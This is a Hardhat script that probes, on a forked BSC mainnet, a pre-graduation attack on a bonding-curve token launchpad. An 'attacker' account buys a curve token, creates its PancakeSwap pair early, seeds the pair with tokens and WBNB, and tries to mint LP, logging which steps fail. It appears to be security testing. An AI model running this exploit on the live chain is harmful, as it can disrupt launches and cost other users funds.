import { network } from 'hardhat';
const { ethers } = await network.create('bscMainnetFork');
await ethers.provider.send('evm_mine', []);
const IMPL = '0x7330d8865f4b6800b72bdd73e2007833a5d45c94', WBNB = '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c', TM2 = '0x5c952063c7fc8610ffdb798152d69f0b9550762b', FACTORY = '0xca143ce32fe78f1f7019d7d551a6402fc5350c73';
const E18 = 10n ** 18n;
const [deployer, user, executor, attacker, feeWallet] = await ethers.getSigners();
const tm = new ethers.Contract(TM2, ['function _tokenCount() view returns (uint256)', 'function _tokens(uint256) view returns (address)', 'function buyTokenAMAP(address token, address to, uint256 funds, uint256 minAmount) payable',
  'function _tokenInfos(address) view returns (address base, address quote, uint256 template, uint256 totalSupply, uint256 maxOffers, uint256 maxRaising, uint256 launchTime, uint256 offers, uint256 funds, uint256 lastPrice, uint256 K, uint256 T, uint256 status)'], attacker);
const TABI = ['function balanceOf(address) view returns (uint256)', 'function transfer(address,uint256) returns (bool)', 'function quote() view returns (address)', 'function pair() view returns (address)', 'function _mode() view returns (uint256)', 'function owner() view returns (address)', 'function totalSupply() view returns (uint256)', 'function deposit() payable', 'function approve(address,uint256) returns (bool)'];
const cloneCode = '0x363d3d373d3d3d363d73' + IMPL.slice(2) + '5af43d82803e903d91602b57fd5bf3';
const count = Number(await tm._tokenCount());
let coin = null, info;
for (let i = count - 1; i > count - 200 && !coin; i--) {
  const t = await tm._tokens(i);
  if ((await ethers.provider.getCode(t)) !== cloneCode) continue;
  const c = new ethers.Contract(t, TABI, attacker);
  if ((await c.quote()).toLowerCase() !== WBNB.toLowerCase()) continue;
  info = await tm._tokenInfos(t);
  if (info.funds > E18 / 5n && info.status === 0n) coin = c;
}
console.log('curve coin', coin?.target, 'status', info?.status, 'funds', info?.funds, 'mode', await coin._mode(), 'owner', await coin.owner(), 'pair()', await coin.pair());
const factory = new ethers.Contract(FACTORY, ['function createPair(address,address) returns (address)', 'function getPair(address,address) view returns (address)'], attacker);
let pairAddr = await factory.getPair(coin.target, WBNB);
console.log('existing pancake pair', pairAddr);
const tryit = async (name, f) => { try { const r = await (await f()).wait(); console.log(name, 'ok'); return true; } catch (e) { console.log(name, 'FAILED:', (e.shortMessage || e.message).slice(0, 200)); return false; } };
await tryit('attacker buys on the curve', () => tm.buyTokenAMAP(coin.target, attacker.address, E18 / 10n, 0n, { value: E18 / 10n }));
const have = await coin.balanceOf(attacker.address);
console.log('attacker coins', have);
if (pairAddr === ethers.ZeroAddress) { await tryit('createPair', () => factory.createPair(coin.target, WBNB)); pairAddr = await factory.getPair(coin.target, WBNB); }
await tryit('plain transfer to a wallet', () => coin.transfer(user.address, have / 10n));
await tryit('transfer coins to the pancake pair before graduation', () => coin.transfer(pairAddr, have / 2n));
const pair = new ethers.Contract(pairAddr, ['function mint(address) returns (uint256)', 'function balanceOf(address) view returns (uint256)'], attacker);
const w = new ethers.Contract(WBNB, TABI, attacker);
await (await w.deposit({ value: E18 })).wait();
await (await w.transfer(pairAddr, E18 / 100n)).wait();
await tryit('mint LP', () => pair.mint(attacker.address));
